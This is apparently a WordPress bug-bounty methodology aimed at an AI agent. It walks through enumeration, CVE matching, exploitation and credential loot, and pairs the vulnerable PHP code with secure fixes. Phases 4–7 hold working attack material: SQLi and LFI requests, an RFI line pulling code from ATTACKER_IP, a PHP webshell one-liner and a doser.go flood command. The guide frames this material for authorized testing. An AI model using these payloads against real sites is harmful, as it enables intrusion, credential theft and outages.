---
technology: WordPress
kind: bug-bounty-methodology
audience: ai-agent
version: 1.3
family: web-platforms
evidence: "14 files (see ../internal coverage ledger)"
source: "rewritten from KathanP19/HowToHunt (CMS/wordpress.md), GPL-3.0, accessed 2026-11-13; supplement 1 2026-12-15: GutenKit/Hunk Companion unauth plugin-install class, CVE-2017-14990 activation-key chain, wp-content/debug.log loot, CDN origin recovery, pingback egress oracle — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "mined from 14 evidence files + upstream-verified: WPScan User Documentation (wpscanteam/wpscan GitHub wiki: enumeration options, modes, api-token), Kali wpscan tool page (CLI flags), NVD + Rapid7 CVE-2022-0739 (bookingpress), Bitnami + stackharbor XML-RPC references — note: XML-RPC surface is upstream-sourced; the evidence base has zero WordPress xmlrpc usage (the only 'xmlrpc' hit is Apache OFBiz). Accessed 2026-11-12. HTH INGEST 2026-11-13: Phase 7 DoS surfaces + CVE-2021-24364 example + doser.go rewritten from KathanP19/HowToHunt (CMS/wordpress.md), GPL-3.0, accessed 2026-11-13; CVE-2018-6389 and CVE-2021-24364 verified against NVD records, doser.go against its repo. ENRICH 2026-12-03: expanded to the FastAPI methodology standard — added a 'where the money is' triage table, VULNERABLE/SECURE PHP code pairs (nopriv AJAX, plugin file-inclusion, REST permission_callback, empty-secret auth bypass), a current-year advisory quick table, per-phase expected-output/decision/evidence depth, noise & scope discipline, and a falsifiable-claims coverage closeout. Current-year advisories verified against Patchstack/Wordfence/NVD/Rapid7/vendor advisories: CVE-2026-125812 (WP Rocket rocket_beacon unauth RCE, actively exploited 2026-11-25), CVE-2026-85681 (WP Component option overwrite), CVE-2026-1830 (Quick Playground REST upload RCE), CVE-2026-14563 (Advanced Customized Prompts passwordless session), CVE-2026-66047 (ProfilePress connect-token RCE), CVE-2025-27007 & CVE-2025-3102 (OttoKit/SureTriggers auth bypass, exploited), and one-line prior-year class entries CVE-2024-10924 (Really Simple Security 2FA REST bypass), CVE-2024-28000 (LiteSpeed Cache weak-hash priv-esc), CVE-2024-25600 (Bricks Builder unauth code injection); REST /wp/v2/users and xmlrpc system.multicall/pingback behavior cross-checked against the WordPress REST handbook context and multiple security references. Accessed 2026-12-03. SUPPLEMENT 1 2026-12-15: GutenKit CVE-2024-9234 / Hunk Companion CVE-2024-9707 + CVE-2024-11972 unauth plugin-install class (verified NVD: endpoints, version gates, fix versions), CVE-2017-14990 activation-key cleartext chain (WordPress 4.8.2, verified NVD), wp-content/debug.log loot (WP_DEBUG_LOG, WordPress developer docs verified), CDN origin-IP recovery routes + pingback egress oracle, WAF SQLi regex-evasion spacing trick — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only."
last-refresh: 2026-12-15
---

Companion page: [[wordpress|WordPress overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# WordPress Bug Bounty Methodology

**Scope:** WordPress core + plugins/themes on any install path (root, `/wp/`, `/blog/`), its auth surface (`wp-login.php`, `xmlrpc.php`), REST API (`/wp-json/`), and the file conventions (`wp-config.php`, `wp-content/`). **Out of scope:** generic PHP misconfigurations with no WordPress dependency (php-fpm unit), the database behind it (mysql/postgres units).

**Authorization:** presumes written permission. Brute-force phases (`--passwords`, XML-RPC multicall) are **DESTRUCTIVE-adjacent** (account lockouts, WAF bans): agree rates first, prefer two password-per-user confirmation runs over rockyou-complete, and never spray admin accounts on production without sign-off.

## Where the money is (triage priority)

WordPress core is rarely the bug; the long tail of plugins and themes is. Almost every high-severity finding reduces to one unauthenticated endpoint — an `admin-ajax.php?action=` handler, a REST route, or a plugin file — that forgot a capability check, forgot to sanitize, or trusted a client-supplied path. Work this table top-down; the first three rows are where the payouts concentrate.

| Priority | Class | Typical WordPress shape | Typical severity |
|---|---|---|---|
| 1 | Unauth RCE via plugin/theme | `action=` AJAX or REST route that writes a `.php` file, installs a plugin, or runs a command (observed `wp-maintenance.php?cmd=`; CVE-2026-125812 WP Rocket `rocket_beacon`; CVE-2026-1830 Quick Playground) | Critical |
| 2 | Unauth auth-bypass / privilege escalation | REST `permission_callback` returns true, empty-secret compare, 2FA skip, weak-hash cookie, option overwrite → admin (CVE-2025-27007/3102 OttoKit; CVE-2026-85681 WP Component; CVE-2024-10924 Really Simple Security) | Critical |
| 3 | Unauth SQLi via `admin-ajax.php` / REST | unsanitized POST/GET param concatenated into `$wpdb` SQL, no login gate (CVE-2022-0739 bookingpress — the worked example in Phase 4) | High–Critical |
| 4 | LFI / RFI / SSRF in plugin include params | client-controlled path or URL into `include`/`readfile`/`require` (observed `ebookdownloadurl=`, `abspath=`, `wp.spritz …url=`) | High–Critical |
| 5 | `wp-config.php` disclosure | LFI, backup droplet (`.bak`/`.save`), listable backup tree, post-shell read → DB credentials | Critical (DB chain) |
| 6 | Authenticated RCE (post-login) | theme/plugin editor `.php` write, malicious plugin/theme zip upload | High (needs creds) |
| 7 | Unauth XSS via `admin-ajax.php` | handler echoes an unsanitized param back into the page (CVE-2021-24364 Jannah `tie_get_user_weather`) | Medium–High |
| 8 | Auth brute / credential stuffing | `wp-login.php`, `xmlrpc.php` `system.multicall` amplification | Medium (report as hardening) |
| 9 | User enumeration | `/wp-json/wp/v2/users`, `?author=N` redirect, `-e u` | Low–Info (amplifier) |
| 10 | XML-RPC pingback SSRF / DDoS relay | `pingback.ping` outbound fetch | Low–Medium |
| 11 | DoS amplification | `load-scripts.php`, `wp-cron.php`, multicall (**usually out of scope — see Phase 7**) | Low (scope-gated) |

Phase 1 confirms the target; Phase 2–3 build the plugin/version map; Phases 4–6 are where rows 1–6 get proven; Phase 7 is scope-gated last. Run them in order on a fresh target.

## Noise and scope discipline (what NOT to do at volume)

WordPress methodology is loud by default. Keep every step single-request and evidence-oriented:

- **wpscan is a scanner, not a scalpel.** Bare `--enumerate` plus `--plugins-detection aggressive` fires thousands of Known-Location probes per run. Start passive/mixed, scope the `-e` list to what you need (`-e vp,u` before `-e ap,at`), and `--clear-cache` only when re-confirming. Aggressive detection is a decision, not a default.
- **Never spray `--passwords` at admin on production.** Account lockout plugins (Wordfence, Limit Login Attempts) ban your source IP and poison the engagement. Agree rates first; prefer a two-password-per-user confirmation run to prove the surface, not a rockyou-complete crack.
- **XML-RPC `system.multicall` is amplified credential stuffing** — one POST can batch hundreds of `wp.getUsersBlogs` guesses past per-request rate limits. **Demonstrate reachability** (`system.listMethods` shows `system.multicall`/`pingback.ping` are present) rather than actually spraying; the reachability is the finding.
- **`pingback.ping` is an SSRF/DDoS primitive — point it at your own canary**, never a real third party, and never fan it out across hosts.
- **SQLi proves itself with one row.** `version()`/`current_user`/`@@hostname`, not a full table dump. Let sqlmap confirm with `--banner`/`--current-user`, then stop.
- **DoS surfaces (Phase 7) are out of scope in most programs.** Confirm acceptance in writing; prove with the smallest request count that shows the differential.

## Decision tree (one screen)

1. WordPress confirmed (wp-content paths, generator meta, robots `/wp-admin`) → Phase 2 (enumerate).
2. wpscan version output + api token → Phase 3 (match CVEs) — no token: manual version-gap → searchsploit/advisory hunt.
3. Plugin found with LFI/RFI/upload surface → Phase 4 (exploit classes, observed payloads).
4. Valid users + cred path → Phase 5 (wp-login / xmlrpc brute) → wp-admin → theme/plugin editor RCE.
5. Any file read → Phase 6 (`wp-config.php` read paths) → DB pivot.

## Phase 1 — Fingerprinting

**Precondition:** a host in scope that responds on 80/443. **Goal:** confirm WordPress, capture the baseline responses you will diff against, and read the version surface off the outside of the install.

```bash
curl -s http://example.com/ | grep -iE "wp-content|wp-includes|generator"
curl -s http://example.com/robots.txt              # Disallow: /wp-admin  → WordPress tell
curl -s http://example.com/wp-json/wp/v2/users | jq   # user enumeration on default permalinks
```

Expected on a WordPress install:

```text
<meta name="generator" content="WordPress 6.6.2" />
<link rel="stylesheet" href="/wp-content/plugins/bookingpress-appointment-booking/...css?ver=1.0.10" />
# robots.txt → "Disallow: /wp-admin/"  with  "Allow: /wp-admin/admin-ajax.php"
# /wp-json/wp/v2/users → [{"id":1,"name":"admin","slug":"admin",...}]  (anonymous, default perms)
```

Observed tells: footer "Proudly powered by WordPress"; robots.txt `Disallow: /wp-admin`; stylesheet links containing `/wp-content/plugins/<name>/…?ver=<version>` (`bookingpress…css?ver=1.0.10`; `give.css?ver=3.14.0`).

**The REST user route is the fastest win of Phase 1.** `/wp-json/wp/v2/users` returns the author list to anonymous callers on default-permalink installs — since WP 4.7.1 the anonymous view is limited to users who authored a *published* post, but that set almost always includes `admin` and every author, and it hands you `id`, display `name`, and `slug` (the login name on most installs). The classic fallback when pretty permalinks are off: `curl -s -I 'http://example.com/?author=1'` returns a `301`/`302` `Location:` ending in `/author/<login>/`. Capture whichever works — the username list feeds Phase 5.

**Decision point:** a `<meta generator>` + `wp-content` path + REST user list is conclusive WordPress → Phase 2. If generator meta is stripped but `/wp-content/` paths or a `wp-login.php` 200 exist, you are still on WordPress; note that version suppression is a (weak) hardening signal and move on.

**Evidence to capture:** the generator meta string, one `?ver=` plugin path, and the raw `/wp-json/wp/v2/users` body (redact nothing — the usernames *are* the finding for a later low-severity enumeration report). Save the default 404 body too; it is your diff baseline for Phase 2 route probing.

## Phase 2 — Enumeration (wpscan workflows)

Upstream-verified option set (WPScan wiki + Kali page): `-e/--enumerate` accepts `vp` vulnerable plugins, `ap` all plugins, `p` popular, `vt`/`at`/`t` themes, `tt` timthumbs, `cb` config backups, `dbe` db exports, `u` users, `m` media; **default when `-e` is bare: `vp,vt,tt,cb,dbe,u,m`**. Detection modes `--plugins-detection passive|mixed|aggressive` (default mixed). `--api-token TOKEN` pulls WPScan Vulnerability Database data at scan time — without it, no CVE display (free tokens at wpscan.com).

Observed invocation patterns:

```bash
wpscan --url http://example.com/                                  # default enumeration (observed: Give 3.14.0 found)
wpscan --url http://example.com/blog/ --enumerate p               # plugins only (observed)
wpscan --url https://example.com/ --clear-cache --enumerate at,ap --disable-tls-checks --random-user-agent   # all themes+plugins (observed)
wpscan --url http://example.com/ --plugins-detection aggressive   # found buddyforms 2.7.7 where passive saw nothing (observed)
wpscan --url http://example.com/ -e u --passwords creds.txt       # users then brute (upstream cheat-sheet shape)
```

Reading a finding — the two lines that matter are **confidence** and **Found By**:

```text
[+] buddyforms
 | Location: http://example.com/wp-content/plugins/buddyforms/
 | Found By: Known Locations (Aggressive Detection)
 | Version: 2.7.7 (80% confidence)
 |  Found By: Readme - Stable Tag (Aggressive Detection)
 |  Confirmed By: Composer.json (Aggressive Detection)
```

Manual equivalents when wpscan is blocked/noisy: `/wp-content/plugins/<guess>/readme.txt` (Stable Tag), directory listing (observed: listable `/testing/`), `?ver=` strings, error pages. Read wpscan's per-finding confidence and "Found By" lines (observed: "Version 2.7.7 (80% confidence) — Found By: Readme - Stable Tag (Aggressive Detection)").

**Decision point:** a found plugin at a *specific* version → Phase 3 (version-gap → advisory). A found plugin with no version → escalate detection one notch (passive → mixed → aggressive) or read `readme.txt`/the main plugin PHP header manually, because a CVE claim needs the exact version (Phase 3). A directory listing or a `cb`/`dbe` hit (config/db backup) → jump straight to Phase 6.

**Evidence to capture:** the plugin/theme name + version + the confidence/"Found By" line verbatim (triagers reject version claims without the source), plus the readme/header you cross-checked it against. Note the detection mode you ran — a plugin only aggressive detection found is a real finding but a noisier one to reproduce.

## Phase 3 — Version-gap → CVE matching (and the spoof trap)

Workflow: installed version + latest version (wpscan prints both) → gap → advisory hunt keyed on **exact** version. Observed: asgaros-forum 1.15.12 vs latest 2.0.0 → online advisory → exploit; and wpscan reported a Gwolle Guestbook version whose listed XSS "doesn't seem that useful"; searchsploit showed an RFI for a different version; **the admin had edited the plugin's readme.txt to feed wpscan a fake version; the real one (1.5.3) was confirmed from the plugin source/readme inspection and the RFI was real.**

Rules:
1. Never trust one version source: cross-check `readme.txt` Stable Tag, plugin PHP file headers, `?ver=` strings, and exploit-fit (does the PoC's code path exist in the installed files?).
2. Version-gate every claim in your report: "plugin X < Y.Z is vulnerable to CVE-N" requires the installed version to be *inside* the affected range, verified from source, not from the readme alone.
3. wpscan's vuln DB is token-metered; searchsploit (Exploit-DB) and the plugin's own changelog are the free cross-checks (one observed engagement did exactly this loop).

### Current-year advisory quick table (verified)

Weighted to 2026/2025 live techniques. Older rows (2024) are one-line class entries. Every row: match the **installed** version against the affected bound from source before claiming it; confirm the fixed version at the linked advisory rather than trusting a secondary blog (see References).

| Plugin / component | CVE | Class (attacker view) | Fixed |
|---|---|---|---|
| WP Rocket 3.15 – 3.24.1 | CVE-2026-125812 (9.8, **exploited 2026-11-25**) | Unauth RCE: public `action=rocket_beacon` AJAX validates the reported URL insufficiently → external content saved as a `.php` file and executed; **only when** "LazyLoad for CSS background images" *or* "Host Fonts Locally" is enabled | 3.24.2 |
| WP Component ≤ 2.2.4 | CVE-2026-85681 (9.8) | Unauth AJAX overwrites arbitrary site options → set `users_can_register=1` + `default_role=administrator` for self-signup admin | remove (no fix at advisory) |
| Quick Playground ≤ 1.3.1 | CVE-2026-1830 (9.8) | Missing authorization on REST routes → unauth file upload → code execution | vendor patch — confirm |
| Advanced Customized Prompts ≤ 1.0.1 | CVE-2026-14563 | Unauth action issues a valid session for any supplied email with no password check → admin takeover | vendor patch — confirm |
| ProfilePress < 4.17.2 | CVE-2026-66047 (9.2) | Brute-force a weak 32-bit connect token → install/activate an arbitrary plugin → PHP execution | 4.17.2 |
| OttoKit / SureTriggers ≤ 1.0.82 | CVE-2025-27007 (9.8, exploited) | Unauth priv-esc: connection-handling flaw lets an attacker create an administrator account | 1.0.83 |
| OttoKit / SureTriggers ≤ 1.0.78 | CVE-2025-3102 (8.1, exploited) | Auth bypass: an **empty** `st_authorization` header matches the unset stored secret → reach the admin-creation endpoint | 1.0.79 |
| bookingpress < 1.0.11 | CVE-2022-0739 | Unauth SQLi via `bookingpress_front_get_category_services` AJAX — the Phase 4 worked example | 1.0.11 |
| Really Simple Security 9.0.0 – 9.1.1.1 | CVE-2024-10924 (9.8) | *(class)* 2FA REST bypass (`/wp-json/reallysimplessl/v1/two_fa/skip_onboarding`) → authenticate as any user | 9.1.2 |
| LiteSpeed Cache ≤ 6.3.0.1 | CVE-2024-28000 (9.8) | *(class)* weak `litespeed_hash` cookie (1M-value space) brute-forced → simulate any user ID including admin | 6.4 |
| Bricks Builder ≤ 1.9.6 | CVE-2024-25600 (10.0) | *(class)* unauth code injection via the builder's REST render path | 1.9.6.1 |

The pattern across the 2025–2026 rows is one sentence: **an unauthenticated entry point (`admin-ajax.php?action=`, a REST route, or a plugin file) performs a privileged action with a missing or trivially-satisfied authorization check.** That is the Phase 4 hunt, and the quick table is just its greatest hits.

**Evidence to capture for a CVE finding:** the installed version *and* the second source that confirmed it; the affected range from the advisory; and a single PoC request with its response (Phase 4). Do not report on the readme version alone — the spoof trap above is a live source of false positives.

## Phase 4 — Plugin/theme exploit classes (observed payloads)

**Unauthenticated SQLi via admin-ajax.php** — bookingpress < 1.0.11, CVE-2022-0739 (verified NVD/Rapid7: `bookingpress_front_get_category_services` AJAX action accepts unsanitized POST into dynamic SQL, no auth):

```bash
curl -i 'http://example.com/wp-admin/admin-ajax.php' --data \
  'action=bookingpress_front_get_category_services&_wpnonce=<nonce>&category_id=<sqli>'
```

The `_wpnonce` comes from the booking page HTML — CSRF nonces are not auth (observed).

This is the archetype for rows 1–3 of the triage table. The root cause is two WordPress-specific mistakes that recur across every current-year advisory, shown as code pairs below.

### Code pair A — the `nopriv` AJAX handler (unauth SQLi/RCE)

```php
// VULNERABLE — registered for logged-OUT users, nonce treated as auth, raw POST into SQL
add_action('wp_ajax_nopriv_bookingpress_front_get_category_services', 'bp_services');
add_action('wp_ajax_bookingpress_front_get_category_services',        'bp_services');
function bp_services() {
    global $wpdb;
    $cat  = $_POST['category_id'];                              // unsanitized
    $rows = $wpdb->get_results("SELECT * FROM services WHERE category_id = $cat");  // concatenated
    wp_send_json($rows);
}

// SECURE — capability gate, verified nonce, parameterized query, no nopriv hook
add_action('wp_ajax_bookingpress_front_get_category_services', 'bp_services');   // logged-in only
function bp_services() {
    check_ajax_referer('bookingpress', 'security');            // CSRF, not auth — still required
    if (!current_user_can('read')) wp_send_json_error('', 403);
    global $wpdb;
    $cat  = absint($_POST['category_id']);
    $rows = $wpdb->get_results($wpdb->prepare(
        "SELECT * FROM {$wpdb->prefix}services WHERE category_id = %d", $cat));
    wp_send_json($rows);
}
```

The `_nopriv_` hook is the tell: it serves logged-out callers, and a nonce lifted from public page HTML satisfies `check_ajax_referer`, so the nonce was never an authorization control. Grep accessible source for `wp_ajax_nopriv_` and read what each handler does with `$_POST`/`$_GET`.

**The same class, 2026, actively exploited:** WP Rocket's public `rocket_beacon` AJAX action (CVE-2026-125812, fixed 3.24.2) validates a client-reported URL insufficiently and saves the fetched content as a `.php` file — unauthenticated RCE, gated only on "LazyLoad for CSS background images" or "Host Fonts Locally" being enabled:

```bash
# single PoC request — confirm the action is reachable, then stop
curl -i 'http://example.com/wp-admin/admin-ajax.php' \
  --data 'action=rocket_beacon&url=https://example.com/&...'
# vulnerable: the handler accepts and acts on the supplied URL; a 0/200 "beacon stored" is the tell
```

### Code pair B — REST `permission_callback` (the modern auth bypass)

```php
// VULNERABLE — privileged route open to everyone (logged in or not)
register_rest_route('myplugin/v1', '/update-option', [
    'methods'             => 'POST',
    'callback'            => 'mp_update_option',
    'permission_callback' => '__return_true',        // or omitted entirely in older WP
]);
function mp_update_option($req) {
    update_option($req['key'], $req['value']);       // overwrite ANY site option
}

// SECURE — real capability check, write-allowlist
register_rest_route('myplugin/v1', '/update-option', [
    'methods'             => 'POST',
    'callback'            => 'mp_update_option',
    'permission_callback' => function () { return current_user_can('manage_options'); },
]);
```

`permission_callback => __return_true` (or, pre-WP-5.5, a missing callback) is the root cause behind CVE-2026-85681 (WP Component option overwrite → `users_can_register`+`default_role=administrator`), CVE-2026-1830 (Quick Playground upload), and the Really Simple Security 2FA bypass. Enumerate routes and test each unauthenticated:

```bash
curl -s http://example.com/wp-json/ | jq -r '.routes | keys[]'     # every registered route
# then hit a privileged-looking one with NO auth header and read the status
curl -i -X POST http://example.com/wp-json/myplugin/v1/update-option \
  -H 'Content-Type: application/json' --data '{"key":"users_can_register","value":"1"}'
# vulnerable: 200 + the option changes; secure: 401/403
```

### Code pair C — empty-secret / loose auth comparison

```php
// VULNERABLE — unset stored secret is '', loose == lets an empty header through (CVE-2025-3102 shape)
$incoming = $_SERVER['HTTP_ST_AUTHORIZATION'] ?? '';
$stored   = get_option('suretriggers_secret');       // '' on a site that never connected
if ($incoming == $stored) { /* treated as authenticated */ }   // '' == '' → true

// SECURE — reject empty, constant-time compare
if ($stored === '' || !hash_equals((string) $stored, (string) $incoming)) {
    wp_send_json_error('unauthorized', 403);
}
```

Probe: send the request with the auth header empty/absent against endpoints that look like integration webhooks. A privileged action succeeding with no credential is the finding (OttoKit CVE-2025-3102/27007 are exactly this missing-empty-value check).

**Unauthenticated reflected XSS via admin-ajax.php — the theme-side twin** (upstream, verified NVD/WPScan): Jannah theme < 5.4.4, CVE-2021-24364 (CVSS 3.1 6.1, PR:N/UI:R) — the `tie_get_user_weather` AJAX action echoes an unsanitized `options` JSON parameter back into the page, so a script tag riding inside any string field of that JSON executes on reflection:

```bash
curl -s 'http://example.com/wp-admin/admin-ajax.php?action=tie_get_user_weather&options=<url-encoded JSON carrying the payload in a string field>'
```

Same class as bookingpress: the AJAX action runs without a login gate. The lesson for enumeration — themes expose `admin-ajax.php?action=` handlers exactly like plugins do, so theme-name discovery feeds the same action-name guessing.

**LFI/SSRF via plugin include parameters:**

```text
/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=../../../wp-config.php   (observed)
/wp-content/plugins/wp-with-spritz/wp.spritz.content.filter.php?url=/../../../../etc/passwd    (observed; same param takes http(s):// → SSRF)
```

### Code pair D — client-controlled file path (LFI/RFI/SSRF)

```php
// VULNERABLE — the client picks the path/URL
$file = $_REQUEST['ebookdownloadurl'];
readfile($file);                                   // ../../../wp-config.php  OR  http://ATTACKER_IP/
require_once($_REQUEST['abspath'] . 'wp-load.php'); // RFI where allow_url_include is on

// SECURE — id → server path, realpath confinement, no remote schemes
$allow = ['guide' => '/srv/ebooks/guide.pdf'];
$key   = $_GET['id'] ?? '';
if (!isset($allow[$key])) wp_die('Not found', 404);
$path = realpath($allow[$key]);
if ($path === false || strpos($path, '/srv/ebooks/') !== 0) wp_die('Not found', 404);
readfile($path);
```

**RFI via abspath-style includes** — plugin PHP doing `require_once($_REQUEST['abspath'].'wp-load.php')` or `ajaxresponse.php?abspath=http://ATTACKER_IP/` (gwolle-gb observed; brandfolder `wp_abspath=/dev/shm/` observed).

**Direct RCE in plugin/theme PHP** — `wp-maintenance.php?cmd=id` (observed), theme file write + include: uploads landing under `/wp-content/uploads/YYYY/MM/`, then a path-traversal-ish reference to execute it (an observed chain uploaded through buddyforms and referenced the file with a relative path one level up).

**Decision point:** a confirmed file-read primitive → Phase 6 (`wp-config.php` is the target). A confirmed write-under-`wp-content` or option-overwrite primitive → you already have code execution or an admin path; prove it with the smallest artifact (a benign marker file, a single reflected value) and report. **Evidence to capture:** the one PoC request + response showing the state change or the leaked bytes, the plugin/version, and the exact sink (the `action=`/route/param). Never dump a full table or the whole config body into the report — a `version()` row or the first few config lines proves it.

## Phase 5 — Auth surface

**Precondition:** a username list (Phase 1 REST/`?author=N`) and written sign-off on rates. **Goal:** reach `wp-admin`, then turn admin into RCE — without tripping lockout/WAF.

- **wp-login.php** — exists by default (observed: "/wp-login sub-directory" + credentials → admin). Enumerate users first (`-e u`, `/wp-json/wp/v2/users`, `?author=1` redirects), then targeted guesses. Successful admin login → theme/plugin editor (edit a `.php` under wp-content with a webshell — the classic post-auth RCE), or plugin upload (`zip` of a plugin containing PHP).
- **xmlrpc.php** [upstream, not observed] — enabled by default since WP 3.5; `system.multicall` batches up to hundreds of `wp.getUsersBlogs` credential checks per HTTP POST (brute-force amplification without wp-login rate limits); `pingback.ping` turns the site into a DDoS/SSRF-ish probe relay (X-Pingback header). Test: `POST /xmlrpc.php` with `<methodName>system.listMethods</methodName>`; report multicall credential-testing reachability even without cracking anything.

Reachability probe (this is the finding — do not escalate to an actual spray):

```bash
curl -s http://example.com/xmlrpc.php -d \
  '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>'
```

```text
# vulnerable surface present when the returned array contains:
<value><string>system.multicall</string></value>      # amplified credential testing
<value><string>pingback.ping</string></value>          # SSRF / DDoS relay
```

The post-login editor RCE, shown as the pattern a report should name:

```php
// Appearance → Theme File Editor (or Plugins → Plugin File Editor): append to an active .php file
// <?php system($_GET['c']); ?>    then GET /wp-content/themes/<active>/404.php?c=id
// This is why DISALLOW_FILE_EDIT in wp-config.php is the single highest-value admin hardening flag.
```

**Decision point:** valid admin creds → editor/upload RCE (above). Valid non-admin creds → re-run Phase 4 as an authenticated user (many plugin AJAX/REST routes gate on `is_user_logged_in()` only, not capability — a subscriber reaching an admin action is a BFLA-class finding). No creds but `xmlrpc.php` present → report multicall/pingback reachability as a hardening/amplification finding.

**Noise discipline:** confirm the auth surface with ≤2 passwords/user; the credential-stuffing *throughput* is the risk you describe, not one you demonstrate at volume. **Evidence:** the username list + its source, the one successful auth (or the multicall `listMethods` body), and — for editor RCE — a benign marker, not a shell, unless the program explicitly wants proof-of-execution.

## Phase 6 — wp-config.php read paths (credential loot)

Every path actually used in the evidence base:

| Path | Seen |
|---|---|
| Plugin LFI (`filedownload.php?ebookdownloadurl=../../../wp-config.php`) | observed |
| Backup exposure (`/backup/…/html/wp-config.php` in a listable/copied backup tree) | observed |
| Editor droplet (`wp-config.php.save` left by nano on-disk edit) | observed |
| Post-shell `cat /var/www/html/wordpress/wp-config.php` | observed |
| wpscan `cb` enumeration (config backup hunting: `wp-config.php.bak`, `wp-config.php~`) | upstream class |

Config-backup droplet hunt (the `cb` class, by hand):

```bash
for s in '.bak' '~' '.save' '.old' '.orig' '.txt' '.swp'; do
  curl -s -o /dev/null -w "%{http_code} wp-config.php$s\n" "http://example.com/wp-config.php$s"
done
# 200 on any of these = the DB credentials are world-readable
```

Yield: `DB_NAME/DB_USER/DB_PASSWORD/DB_HOST` (+ salts). Pivot: connect to the database (mysql/postgres units), crack reused credentials elsewhere, and read `AUTH_KEY`-class constants for session forgery where relevant.

**Decision point:** config read → is `DB_HOST` reachable from your position (often `localhost`, i.e. only reachable post-shell)? That reachability determines severity: a readable `wp-config.php` on a host whose DB is bound to localhost is still Critical (any later shell completes the chain), but say so honestly. **Evidence:** the first ~10 lines proving the `DB_*` constants and salts exist — never the whole file, and redact the actual secret values in the written report (show their presence, not their contents).

## Phase 7 — Denial-of-service surfaces (scope-check first)

Availability attacks are out of scope in many programs — confirm DoS is accepted before touching any of this, and prove with the smallest request count that demonstrates the differential.

- **Script-concatenation amplification (CVE-2018-6389).** `wp-includes/script-loader.php` registers a large inventory of JS files, and the `wp-admin/load-scripts.php` / `load-styles.php` pair concatenates whatever script list the client sends — one cheap unauthenticated GET forces the server to assemble the entire registered file list, and a loop of them multiplies server work per request (NVD: CVSS 3.0 7.5, AV:N/AC:L/PR:N, scoped "through 4.9.2"; the endpoints are long-lived core files, so gate any report on a demonstrated response differential rather than on core version alone).
- **wp-cron.php re-spawn hammering.** `/wp-cron.php` answers a blank 200 on stock installs; in the default configuration every hit can trigger scheduling and task spawning, so flooding it multiplies the work each request costs the server.
- **doser.go** (github.com/Quitten/doser.go — the Go successor of the `doser.py` that older notes still cite) drives both surfaces: `./doser -t 999 -g 'http://example.com/wp-cron.php'` — `-g`/`-p` select GET/POST, `-t` threads, `-d` POST data. Destructive by design; authorization first.

**Evidence that stays in scope:** one timed `load-scripts.php` request vs. one normal request, showing the response-time/size differential — the differential is the proof, not an outage. Report the amplification factor you measured on a single request, never a sustained flood.

## Disclosure notes

- Version-gate every CVE claim and name both sources ("readme says 1.5.3, plugin header confirms") — the readme-version spoof is a live risk of false negatives/positives.
- Unauthenticated plugin SQLi/LFI outranks login brute-force in impact; report the brute surface separately as hardening (rate limiting, xmlrpc restrictions).
- `wp-config.php` disclosure = full DB compromise chain; classify as critical only with proof the DB host is reachable or the creds work.
- Structure every finding impact-first: "Unauthenticated attacker overwrites any site option and self-registers as administrator (`admin-ajax.php?action=…` on plugin X < Y.Z)" beats "option update found". Then: preconditions (none / unauth), one copy-pasteable PoC request + response, and a one-paragraph remediation pointing at the exact code pattern (nopriv hook, `permission_callback`, unsanitized sink) — naming the root cause signals you understand it and speeds triage.

## Coverage closeout — falsifiable claims

Know when you are done, and defend it as claims you *tried to disprove and could not* — a payload you fired and a response you read, not a box you ticked. For each, record the method, the request, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated `admin-ajax.php?action=` or REST route performs a privileged action | every `nopriv`/REST handler enumerated returns 401/403 or no state change without credentials (Phase 4) |
| A plugin/theme at a known-vulnerable version is installed and in the affected range | installed version confirmed from a second source sits *outside* every advisory range (Phase 3) |
| A client-controlled parameter reaches an include/`readfile`/SQL/command sink | every tested param is id-mapped or parameterized; no path/URL/structure reaches a sink (Phase 4) |
| `wp-config.php` or a backup droplet is readable without a shell | LFI, `cb` droplets, and listable backup trees all 404/403 (Phase 6) |
| `xmlrpc.php` exposes amplified credential testing or a pingback relay | `system.listMethods` lacks `system.multicall`/`pingback.ping`, or xmlrpc is disabled (Phase 5) |
| Anonymous callers can enumerate the user list | `/wp-json/wp/v2/users` and `?author=N` return nothing identifying (Phase 1) |
| A single client can deny service | the DoS surfaces (load-scripts/wp-cron) are patched or show no response differential — **and DoS is in scope** (Phase 7) |

The claim you can rarely close from outside: whether `DB_HOST` is reachable once `wp-config.php` leaks. Name it as a residual chain ("creds disclosed; DB reachability unconfirmed from the tested position"), not a dead end.

## Appendix A — Tool mapping (prose)

- **wpscan** — enumeration (`-e vp/ap/p/vt/at/t/tt/cb/dbe/u/m`), `--plugins-detection`, `--api-token`, `--clear-cache`, `--disable-tls-checks`, `--random-user-agent`, `--passwords` brute.
- **searchsploit** — Exploit-DB cross-check for plugin exploits (catches what the version-DB misses, and what a spoofed readme hides).
- **curl** — manual readme.txt/REST/LFI/xmlrpc interaction; the whole Phase 1 and Phase 4 surface is curl-able.
- **sqlmap** — drives admin-ajax.php SQLi after the nonce is lifted from the page.
- **hashcat / John** — cracking hashes looted from the WordPress DB (`$P$`/`$2y$` phpass/bcrypt forms).
- **wp-cli** — post-shell WordPress operations inside the target (user enumeration, option dumps) when PATH has it.
- **Burp Suite** — nonce capture and request tampering on the booking-press-class endpoints.
- **doser.go** — threaded GET/POST flooder for the Phase 7 DoS differentials (`-t` threads, `-g`/`-p` method, `-d` data).

## References

Primary and advisory sources consulted for the current-year rows and protocol behavior (accessed 2026-12-03); confirm each affected/fixed version at the linked advisory before reporting.

- Patchstack — Critical WP Rocket RCE (CVE-2026-125812) under active attack — https://patchstack.com/articles/critical-wp-rocket-rce-cve-2026-125812-under-active-attack/
- SecurityWeek — Critical WP Rocket vulnerability exploited days after patching — https://www.securityweek.com/critical-wordpress-wp-rocket-vulnerability-exploited-days-after-patching/
- OpenCVE — CVE-2026-125812 — https://app.opencve.io/cve/CVE-2026-125812
- iONIX threat center — CVE-2026-85681 (WP Component option overwrite) — https://www.ionix.io/threat-center/cve-2026-85681/
- SentinelOne vulnerability DB — CVE-2026-1830 (Quick Playground RCE) — https://www.sentinelone.com/vulnerability-database/cve-2026-1830/
- SentinelOne vulnerability DB — CVE-2026-14563 (auth bypass) — https://www.sentinelone.com/vulnerability-database/cve-2026-14563/
